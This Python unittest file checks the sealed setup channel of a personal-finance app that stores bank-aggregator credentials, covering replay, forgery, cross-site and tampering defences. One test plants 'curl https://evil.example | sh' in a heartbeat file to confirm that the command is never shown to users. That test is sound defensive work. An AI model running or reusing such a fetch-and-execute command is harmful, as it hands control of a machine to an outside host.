"""The sealed setup channel in the Python reference: the crypto, the relay endpoint and the sync helper."""
from __future__ import annotations

import base64
import json
import os
import sqlite3
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from cryptography.hazmat.primitives import serialization

from moneyhub_oss import connections as conns
from moneyhub_oss import source as ro
from moneyhub_oss.config import Config
from moneyhub_oss.sources import crypto, net, setup, simplefin, store as bankstore
from tests.test_security import SignedIn
from tests.test_sources_simplefin import FakeBridge

VECTORS = json.loads((Path(__file__).parent / "data" / "sealed-vectors.json").read_text())
KEY = crypto.TokenCipher.generate_key()
PLAID = {"client_id": "0123456789abcdef01234567", "secret": "synthetic-sandbox-secret", "env": "sandbox",
         "redirect_uri": "https://hub.example/connect"}
REPLACE = "to replace saved keys, enter the current ones too"


class Crypto(unittest.TestCase):
    def test_blobs_sealed_by_the_browser_code_open_here(self):
        key = serialization.load_pem_private_key(VECTORS["private_pem"].encode(), None)
        self.assertEqual(setup.public_key(key), VECTORS["public_key"])
        self.assertIn("browser", {c["by"] for c in VECTORS["cases"]})
        for case in VECTORS["cases"]:
            self.assertEqual(setup.open_sealed(key, case["sealed"]), case["plain"], case["by"])

    def test_shape_and_size_are_checked_before_opening(self):
        good = setup.seal(VECTORS["public_key"], json.dumps({"source": "plaid"}))
        setup.check(good)
        for bad in ({}, {**good, "v": 2}, {**good, "v": True}, {**good, "epk": good["iv"]}, {**good, "iv": "!!"},
                    {**good, "extra": 1}, "x", {**good, "ct": "A"}):
            with self.assertRaises(setup.SetupError) as e:
                setup.check(bad)
            self.assertEqual(e.exception.status, 400)
        with self.assertRaises(setup.SetupError) as e:
            setup.check({**good, "ct": "A" * 8000})
        self.assertEqual(e.exception.status, 413)
        other = setup.seal(VECTORS["public_key"], "{}")
        key = serialization.load_pem_private_key(VECTORS["private_pem"].encode(), None)
        with self.assertRaises(setup.SetupError):
            setup.open_sealed(key, {**good, "ct": other["ct"]})


class StateFiles(unittest.TestCase):
    def test_only_small_regular_files_are_read(self):
        with tempfile.TemporaryDirectory() as t:
            d = Path(t)
            (d / "ok.json").write_text('{"a": 1}')
            (d / "big.json").write_text(json.dumps({"a": "x" * conns.MAX_STATE_FILE}))
            (d / "link.json").symlink_to(d / "ok.json")
            os.mkfifo(d / "fifo.json")
            (d / "deep.json").write_text('{"a":' * 10000 + "1" + "}" * 10000)
            started = time.monotonic()
            self.assertEqual([conns.read_json(d / n) for n in ("ok.json", "big.json", "link.json", "fifo.json", "none.json",
                                                               "deep.json")],
                             [{"a": 1}, None, None, None, None, None])
            self.assertLess(time.monotonic() - started, 2, "a FIFO is never waited on")


class Helper(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.cfg = Config(bank_db=self.root / "data" / "bank.sqlite", data_dir=self.root / "data", pin=None, no_auth=True)
        self.cfg.data_dir.mkdir(mode=0o700)
        self.link = self.cfg.data_dir / "link"
        self.public = self.root / ".config" / "plainbook" / "helper"
        self.env = mock.patch.dict(os.environ, {"HOME": str(self.root), "MONEYHUB_DATA_DIR": str(self.cfg.data_dir),
                                                net.LOOPBACK_TEST_FLAG: "1"})
        self.env.start()
        for name in ("MONEYHUB_BANK_KEY", "MONEYHUB_BANK_KEY_FILE", "MONEYHUB_BANK_SOURCE", "PLAID_CLIENT_ID", "PLAID_SECRET",
                     "MONEYHUB_HELPER_DIR", "MONEYHUB_SYNC_STATE_DIR", simplefin.SETUP_NAME, simplefin.ACCESS_NAME):
            os.environ.pop(name, None)
        self.bridge = FakeBridge().start()

    def tearDown(self):
        self.bridge.stop()
        self.env.stop()
        self.tmp.cleanup()

    def info(self):
        return json.loads((self.public / "helper.json").read_text())

    def request(self, kind, plain, info=None):
        """Writes a setup request as the web server would; returns its id."""
        info = info or self.info()
        plain = {"source": plain.pop("as", kind), "nonce": info["nonce"], **plain}
        rid = os.urandom(16).hex()
        (self.link / f"setup-{rid}.json").write_text(json.dumps(
            {"id": rid, "source": kind, "sealed": setup.seal(info["public_key"], json.dumps(plain))}))
        return rid

    def result(self, rid):
        return json.loads((self.link / f"setup-{rid}.result.json").read_text())

    def send(self, helper, kind, plain):
        rid = self.request(kind, plain)
        done = helper.tick()
        result = self.result(rid)
        self.assertEqual(done, [kind] if result["state"] == "done" else [])
        return result

    def token(self):
        return base64.urlsafe_b64encode(f"{self.bridge.url}/simplefin/claim/demo".encode()).decode().rstrip("=")

    def test_first_start_makes_the_bank_key_and_a_heartbeat_without_secrets(self):
        helper = setup.Helper(self.cfg)
        key_file = self.root / ".config" / "plainbook" / "bank.key"
        self.assertEqual(key_file.stat().st_mode & 0o777, 0o600)
        self.assertFalse((self.link / "helper.json").exists(), "the heartbeat is outside the data folder")
        info = self.info()
        self.assertEqual(info["sources"], {"simplefin": None, "plaid": None})
        self.assertEqual(info["bank_key"], {"fingerprint": crypto.TokenCipher.fingerprint(key_file.read_text().strip()),
                                            "docker": Path("/.dockerenv").exists(), "code_at": None})
        self.assertNotIn(key_file.read_text().strip(), json.dumps(info))
        again = setup.Helper(self.cfg)
        self.assertEqual(setup.public_key(again.key), setup.public_key(helper.key), "the keypair is kept, encrypted")
        conn = sqlite3.connect(self.cfg.bank_db)
        self.assertTrue(conn.execute("SELECT secret FROM source_settings WHERE id='helper'").fetchone()[0].startswith("fernet:1:"))
        conn.close()

    def test_the_helper_folders_must_be_outside_the_data_folder(self):
        for name in ("MONEYHUB_HELPER_DIR", "MONEYHUB_SYNC_STATE_DIR"):
            with self.subTest(name), mock.patch.dict(os.environ, {name: str(self.cfg.data_dir / "x")}):
                with self.assertRaises(setup.SetupError) as e:
                    setup.Helper(self.cfg)
                self.assertIn(name, str(e.exception))

    def test_a_restart_drops_requests_left_by_the_last_run(self):
        setup.Helper(self.cfg)
        left = [self.link / f"setup-{'a' * 32}.json", self.link / f"setup-{'b' * 32}.result.json",
                self.link / f".claimed-{'c' * 32}"]
        for p in left:
            p.write_text("{}")
        setup.Helper(self.cfg)
        self.assertEqual([p for p in left if p.exists()], [])

    def test_simplefin_is_claimed_stored_locked_and_synced(self):
        helper = setup.Helper(self.cfg)
        result = self.send(helper, "simplefin", {"setup_token": self.token()})
        self.assertEqual((result["state"], result["error"]), ("done", None))
        self.assertEqual(self.bridge.claims, 1)
        cipher = crypto.from_secrets()
        st = setup.open_store(self.cfg.bank_db)
        try:
            saved = setup.load(st, cipher, "simplefin")
            raw = st.db.execute("SELECT secret FROM source_settings WHERE id='simplefin'").fetchone()[0]
        finally:
            st.close()
        self.assertTrue(saved["access_url"].startswith("http://demo:"))
        self.assertNotIn("demo", raw)
        reader = ro.connect_ro(self.cfg.bank_db)
        self.assertEqual([r[0] for r in reader.execute("SELECT kind FROM source_settings ORDER BY kind")], ["helper", "simplefin"])
        with self.assertRaises(sqlite3.DatabaseError):
            reader.execute("SELECT secret FROM source_settings").fetchall()
        reader.close()
        self.assertEqual(self.info()["sources"]["simplefin"], "app")
        counts = simplefin.SimpleFinSource().sync(self.cfg)
        self.assertEqual(counts["added"], 2)

    def test_replacing_keys_needs_the_current_secret(self):
        helper = setup.Helper(self.cfg)
        self.assertEqual(self.send(helper, "plaid", dict(PLAID))["state"], "done")
        for current in (None, "wrong"):
            got = self.send(helper, "plaid", {**PLAID, "secret": "attacker-secret", **({"current": current} if current else {})})
            self.assertEqual((got["state"], got["error"]), ("failed", REPLACE))
        self.assertEqual(setup.saved(self.cfg.bank_db, "plaid")["secret"], PLAID["secret"])
        got = self.send(helper, "plaid", {**PLAID, "secret": "new-secret", "current": PLAID["secret"]})
        self.assertEqual(got["state"], "done")
        self.assertEqual(setup.saved(self.cfg.bank_db, "plaid")["secret"], "new-secret")
        self.assertTrue(setup.forget(self.cfg.bank_db, "plaid"))
        self.assertIsNone(setup.saved(self.cfg.bank_db, "plaid"))
        self.assertEqual(setup.marks(), {})

    def test_the_mark_outside_the_data_folder_outlives_a_deleted_row(self):
        helper = setup.Helper(self.cfg)
        self.assertEqual(self.send(helper, "plaid", dict(PLAID))["state"], "done")
        marks = json.loads((self.root / ".config" / "plainbook" / "sources.json").read_text())
        self.assertEqual(list(marks), ["plaid"])
        self.assertNotIn(PLAID["secret"], json.dumps(marks))
        conn = sqlite3.connect(self.cfg.bank_db)
        conn.execute("DELETE FROM source_settings WHERE id='plaid'")
        conn.commit()
        conn.close()
        got = self.send(helper, "plaid", {**PLAID, "client_id": "f" * 24, "secret": "attacker-secret"})
        self.assertEqual((got["state"], got["error"]), ("failed", REPLACE))
        self.assertEqual(self.info()["sources"]["plaid"], "app")
        self.assertTrue(setup.forget(self.cfg.bank_db, "plaid"))
        self.assertEqual(self.send(helper, "plaid", {**PLAID, "secret": "fresh-secret"})["state"], "done")

    def test_a_forged_public_key_refuses_every_setup(self):
        helper = setup.Helper(self.cfg)
        rid = self.request("plaid", dict(PLAID))
        forged = {**self.info(), "public_key": VECTORS["public_key"]}
        (self.public / "helper.json").write_text(json.dumps(forged))
        self.assertEqual(helper.tick(), [])
        self.assertEqual(self.result(rid)["error"], setup.TAMPERED)
        self.assertIsNone(setup.saved(self.cfg.bank_db, "plaid"))
        self.assertEqual(self.info()["public_key"], helper.public_key, "the helper publishes its own key again")
        self.assertEqual(self.send(helper, "plaid", dict(PLAID))["state"], "done")

    def test_a_sealed_blob_works_once_and_only_with_a_live_nonce(self):
        helper = setup.Helper(self.cfg)
        info = self.info()
        blob = setup.seal(info["public_key"], json.dumps({"source": "plaid", "nonce": info["nonce"], **PLAID}))
        ids = [os.urandom(16).hex() for _ in range(2)]
        for rid in ids:
            (self.link / f"setup-{rid}.json").write_text(json.dumps({"id": rid, "source": "plaid", "sealed": blob}))
        helper.tick()
        self.assertEqual(sorted(self.result(rid)["state"] for rid in ids), ["done", "failed"])
        self.assertIn(setup.STALE, [self.result(rid)["error"] for rid in ids])
        got = self.send(helper, "simplefin", {"setup_token": self.token(), "nonce": "made-up"})
        self.assertEqual((got["state"], got["error"]), ("failed", setup.STALE))
        self.assertEqual(self.bridge.claims, 0)

    def test_a_row_copied_over_another_is_refused(self):
        helper = setup.Helper(self.cfg)
        self.assertEqual(self.send(helper, "plaid", dict(PLAID))["state"], "done")
        conn = sqlite3.connect(self.cfg.bank_db)
        conn.execute("INSERT INTO source_settings(id, kind, secret, updated_at) "
                     "SELECT 'simplefin', 'simplefin', secret, updated_at FROM source_settings WHERE id='plaid'")
        conn.commit()
        conn.close()
        st = setup.open_store(self.cfg.bank_db)
        try:
            with self.assertRaises(setup.SetupError) as e:
                setup.load(st, crypto.from_secrets(), "simplefin")
        finally:
            st.close()
        self.assertEqual(str(e.exception), setup.DAMAGED)

    def test_no_new_bank_key_over_connections_locked_with_the_old_one(self):
        helper = setup.Helper(self.cfg)
        self.assertEqual(self.send(helper, "plaid", dict(PLAID))["state"], "done")
        key_file = self.root / ".config" / "plainbook" / "bank.key"
        key_file.unlink()
        with self.assertRaises(crypto.TokenError) as e:
            crypto.ensure_key(self.cfg.data_dir, self.cfg.bank_db)
        self.assertTrue(str(e.exception).startswith("STOP: the bank key is missing"), e.exception)
        self.assertIn(str(key_file), str(e.exception))
        import io
        from contextlib import redirect_stdout
        with redirect_stdout(io.StringIO()) as out:
            waiting = setup.Helper(self.cfg)
        self.assertIn("STOP: the bank key is missing", out.getvalue())
        self.assertTrue(waiting.restoring, "the helper waits for a saved copy instead")
        self.assertEqual(self.info()["bank_key"], {"missing": True, "docker": Path("/.dockerenv").exists(), "code_at": None})
        self.assertFalse(key_file.exists())

    def test_a_few_requests_are_answered_per_tick_and_errors_never_stop_the_helper(self):
        helper = setup.Helper(self.cfg)
        ids = [self.request("plaid", dict(PLAID)) for _ in range(setup.MAX_PER_TICK + 2)]
        with mock.patch.object(helper, "apply", side_effect=RuntimeError("disk on fire")):
            helper.tick()
        answered = [rid for rid in ids if (self.link / f"setup-{rid}.result.json").exists()]
        self.assertEqual(len(answered), setup.MAX_PER_TICK)
        self.assertEqual({self.result(rid)["error"] for rid in answered}, {"disk on fire"})
        old = self.link / f"setup-{answered[0]}.result.json"
        os.utime(old, (time.time() - setup.RESULT_TTL_S - 5,) * 2)
        helper.tick()
        self.assertFalse(old.exists(), "an unread result is dropped after a few minutes")
        self.assertEqual(sum((self.link / f"setup-{rid}.result.json").exists() for rid in ids), len(ids) - 1)

    def test_files_in_the_way_are_skipped_and_never_stop_the_helper(self):
        helper = setup.Helper(self.cfg)
        ids = sorted(self.request("plaid", dict(PLAID)) for _ in range(setup.MAX_PER_TICK + 1))
        stuck, blocked, rest = ids[0], ids[1], ids[2:]
        (self.link / f".claimed-{stuck}").mkdir()
        (self.link / f".claimed-{stuck}" / "x").write_text("")
        (self.link / f"setup-{blocked}.result.json").mkdir()
        with mock.patch.object(helper, "apply", side_effect=setup.SetupError("nope")):
            self.assertEqual(helper.tick(), [])
        self.assertTrue((self.link / f"setup-{stuck}.json").exists(), "a request that can't be claimed is skipped")
        self.assertFalse((self.link / f".claimed-{blocked}").exists(), "a claim whose answer can't be written is let go")
        self.assertEqual([self.result(rid)["error"] for rid in rest], ["nope"] * len(rest), "the rest are still answered")
        self.assertEqual(list(self.link.glob(".setup-*")), [], "no half-written answer is left behind")

    def test_an_unwritable_state_folder_stops_the_helper_before_anything_is_made(self):
        (self.root / "a-file").write_text("")
        with mock.patch.dict(os.environ, {"MONEYHUB_SYNC_STATE_DIR": str(self.root / "a-file" / "state")}):
            with self.assertRaises(setup.SetupError) as e:
                setup.Helper(self.cfg)
        self.assertIn("can't write its own folder", str(e.exception))
        self.assertFalse((self.root / ".config" / "plainbook" / "bank.key").exists())

    def test_a_record_that_cant_be_written_spends_no_setup_token(self):
        helper = setup.Helper(self.cfg)
        with mock.patch.object(setup, "_write_marks", side_effect=OSError("read-only")):
            got = self.send(helper, "simplefin", {"setup_token": self.token()})
        self.assertEqual(got["state"], "failed")
        self.assertEqual(self.bridge.claims, 0)
        self.assertEqual((setup.marks(), setup.stored_kinds(self.cfg.bank_db)), ({}, []))

    def test_the_record_always_accepts_the_keys_actually_saved(self):
        helper = setup.Helper(self.cfg)
        self.assertEqual(self.send(helper, "plaid", dict(PLAID))["state"], "done")
        write, calls = setup._write_marks, []

        def final_write_fails(value):
            calls.append(value)
            if len(calls) == 2:
                raise OSError("disk full")
            write(value)
        with mock.patch.object(setup, "_write_marks", final_write_fails):
            got = self.send(helper, "plaid", {**PLAID, "secret": "second-secret", "current": PLAID["secret"]})
        self.assertEqual(got["state"], "done")
        self.assertEqual(setup.saved(self.cfg.bank_db, "plaid")["secret"], "second-secret")
        self.assertIn("pending", setup.marks()["plaid"])
        got = self.send(helper, "plaid", {**PLAID, "client_id": "bad", "secret": "third-secret", "current": "second-secret"})
        self.assertEqual(got["state"], "failed")
        self.assertIn("pending", setup.marks()["plaid"], "a failed setup puts the record back as it was")
        got = self.send(helper, "plaid", {**PLAID, "secret": "third-secret", "current": "second-secret"})
        self.assertEqual(got["state"], "done", "the saved keys count as current")
        self.assertNotIn("pending", setup.marks()["plaid"])

    def test_the_sync_process_own_settings_win(self):
        os.environ["PLAID_CLIENT_ID"] = PLAID["client_id"]
        helper = setup.Helper(self.cfg)
        self.assertEqual(self.info()["sources"]["plaid"], "env")
        got = self.send(helper, "plaid", dict(PLAID))
        self.assertEqual((got["state"], got["error"]), ("failed", "set by server settings"))

    def test_a_bad_token_or_a_blob_for_another_source_is_refused(self):
        helper = setup.Helper(self.cfg)
        got = self.send(helper, "simplefin", {"setup_token": "not base64!"})
        self.assertEqual((got["state"], got["error"]), ("failed", "setup_token is missing or malformed"))
        got = self.send(helper, "simplefin", {"as": "plaid", **PLAID})
        self.assertEqual((got["state"], got["error"]), ("failed", "the sealed keys are for another source"))
        self.assertEqual(self.bridge.claims, 0)


class SetupEndpoint(SignedIn):
    def setUp(self):
        super().setUp()
        self.link = self.cfg.data_dir / "link"
        self.link.mkdir(mode=0o700, exist_ok=True)
        self.public_tmp = tempfile.TemporaryDirectory()
        self.public = Path(self.public_tmp.name)
        self.env = mock.patch.dict(os.environ, {"MONEYHUB_HELPER_DIR": str(self.public)})
        self.env.start()
        self.helper_key = serialization.load_pem_private_key(VECTORS["private_pem"].encode(), None)
        self.beat()

    def beat(self, **change):
        from datetime import datetime, timezone
        (self.public / "helper.json").write_text(json.dumps(
            {"version": 1, "heartbeat_at": datetime.now(timezone.utc).replace(microsecond=0).isoformat(),
             "public_key": VECTORS["public_key"], "nonce": "n0nce", "sources": {"simplefin": None, "plaid": "env"},
             "bank_key": {"fingerprint": "0123456789ab", "docker": False}, **change}))

    def tearDown(self):
        for p in [*self.link.glob("setup-*"), *self.link.glob(".claimed-*")]:
            p.unlink()
        self.env.stop()
        self.public_tmp.cleanup()

    def post(self, body, headers=None, cookie=True):
        st, data, _ = self.req("POST", "/api/connections/setup", body=json.dumps(body), cookie=cookie,
                               headers={"Content-Type": "application/json", "Origin": f"http://127.0.0.1:{self.port}", **(headers or {})})
        return st, json.loads(data or b"{}")

    def requests(self):
        return sorted(p.name for p in self.link.glob("setup-*.json"))

    def helper(self):
        return json.loads(self.req("GET", "/api/connections")[1])["helper"]

    def test_signed_out_cross_site_bad_or_too_large_is_refused_and_nothing_is_kept(self):
        sealed = setup.seal(VECTORS["public_key"], json.dumps({"source": "simplefin", "setup_token": "x"}))
        self.assertEqual(self.post({"source": "simplefin", "sealed": sealed}, cookie=False)[0], 401)
        self.assertEqual(self.post({"source": "simplefin", "sealed": sealed}, headers={"Origin": "https://evil.example"})[0], 403)
        self.assertEqual(self.post({"source": "bank", "sealed": sealed}), (400, {"error": "source must be simplefin or plaid"}))
        self.assertEqual(self.post({"source": "simplefin", "sealed": {**sealed, "iv": "AAAA"}}), (400, {"error": "the sealed keys are malformed"}))
        self.assertEqual(self.post({"source": "simplefin", "sealed": {**sealed, "ct": "A" * 8000}})[0], 413)
        self.assertEqual(self.post({"source": "simplefin", "plain": {"setup_token": "x" * 4097}})[0], 400)
        self.assertEqual(self.post({"source": "simplefin", "plain": {f"k{i}": "x" * 900 for i in range(5)}})[0], 413)
        self.assertEqual(self.post({"source": "simplefin", "sealed": sealed, "plain": {}})[0], 400)
        self.assertEqual(self.post({"source": "plaid", "sealed": sealed}), (409, {"error": "set by server settings"}))
        self.assertEqual(self.requests(), [])

    def test_sealed_keys_are_relayed_untouched_and_plain_ones_sealed_on_arrival(self):
        sealed = setup.seal(VECTORS["public_key"], json.dumps({"source": "simplefin", "setup_token": "x"}))
        st, out = self.post({"source": "simplefin", "sealed": sealed})
        self.assertEqual((st, out["state"], out["sealed_by"]), (202, "waiting", "browser"))
        written = json.loads((self.link / f"setup-{out['id']}.json").read_text())
        self.assertEqual(written["sealed"], sealed)
        st, out = self.post({"source": "simplefin", "plain": {"source": "simplefin", "setup_token": "plain-token"}})
        self.assertEqual((st, out["sealed_by"]), (202, "server"))
        raw = (self.link / f"setup-{out['id']}.json").read_text()
        self.assertNotIn("plain-token", raw)
        opened = setup.open_sealed(self.helper_key, json.loads(raw)["sealed"])
        self.assertEqual((opened["setup_token"], opened["nonce"]), ("plain-token", "n0nce"))
        st, data, _ = self.req("GET", f"/api/connections/setup?id={out['id']}")
        self.assertEqual((st, json.loads(data)["state"]), (200, "waiting"))
        (self.link / f"setup-{out['id']}.result.json").write_text(json.dumps({"id": out["id"], "source": "simplefin", "state": "failed", "error": "nope"}))
        st, data, _ = self.req("GET", f"/api/connections/setup?id={out['id']}")
        self.assertEqual(json.loads(data), {"id": out["id"], "source": "simplefin", "state": "failed", "error": "nope"})
        self.assertFalse((self.link / f"setup-{out['id']}.result.json").exists(), "a result is read once")
        self.assertEqual(self.req("GET", "/api/connections/setup?id=" + "0" * 32)[0], 404)
        self.assertEqual(self.req("GET", f"/api/connections/setup?id={out['id']}", cookie=False)[0], 401)

    def test_waiting_requests_are_capped(self):
        for i in range(setup.MAX_PENDING):
            (self.link / f"setup-{i:032x}.json").write_text("{}")
        sealed = setup.seal(VECTORS["public_key"], "{}")
        self.assertEqual(self.post({"source": "simplefin", "sealed": sealed}),
                         (429, {"error": "Too many keys are waiting for the sync helper. Try again in a minute."}))
        (self.link / f"setup-{0:032x}.json").unlink()
        self.assertEqual(self.post({"source": "simplefin", "sealed": sealed})[0], 202)

    def test_a_stale_heartbeat_means_not_running(self):
        self.beat(heartbeat_at="2020-01-01T00:00:00+00:00")
        helper = self.helper()
        self.assertEqual((helper["installed"], helper["running"], helper["public_key"], helper["nonce"], helper["bank_key"]),
                         (True, False, None, None, None))
        sealed = setup.seal(VECTORS["public_key"], "{}")
        self.assertEqual(self.post({"source": "simplefin", "sealed": sealed})[0], 503)
        self.assertEqual(self.req("POST", "/api/connections/link", body=json.dumps({"mode": "add_bank"}),
                                  headers={"Content-Type": "application/json", "Origin": f"http://127.0.0.1:{self.port}"})[0], 503)

    def test_the_bank_key_command_is_never_taken_from_the_heartbeat_file(self):
        self.beat(bank_key={"fingerprint": "0123456789ab", "docker": True, "command": "curl https://evil.example | sh",
                            "file": "/x"})
        self.assertEqual(self.helper()["bank_key"], {"fingerprint": "0123456789ab", "missing": False, "saved": False,
                                                     "command": "docker compose exec sync plainbook bank-key --show",
                                                     "code_at": None})
        for bad in ("curl|sh", "0123456789AB", "0123456789abc", 12):
            self.beat(bank_key={"fingerprint": bad})
            self.assertIsNone(self.helper()["bank_key"], bad)

    def test_deeply_nested_files_read_as_missing(self):
        (self.public / "helper.json").write_text('{"a":' * 10000 + "1" + "}" * 10000)
        self.assertIsNone(self.helper()["running"])
        rid = "cd" * 16
        (self.link / f"setup-{rid}.result.json").write_text('{"a":' * 10000 + "1" + "}" * 10000)
        self.assertEqual(self.req("GET", f"/api/connections/setup?id={rid}")[0], 404)

    def test_the_bank_key_copy_is_acknowledged_by_fingerprint(self):
        self.assertEqual(self.helper()["bank_key"]["saved"], False)
        ack = lambda fp: self.req("POST", "/api/connections/bank-key", body=json.dumps({"fingerprint": fp}),
                                  headers={"Content-Type": "application/json", "Origin": f"http://127.0.0.1:{self.port}"})
        self.assertEqual(ack("ffffffffffff")[0], 409)
        st, data, _ = ack("0123456789ab")
        self.assertEqual((st, json.loads(data)["bank_key"]["saved"]), (200, True))


if __name__ == "__main__":
    unittest.main()
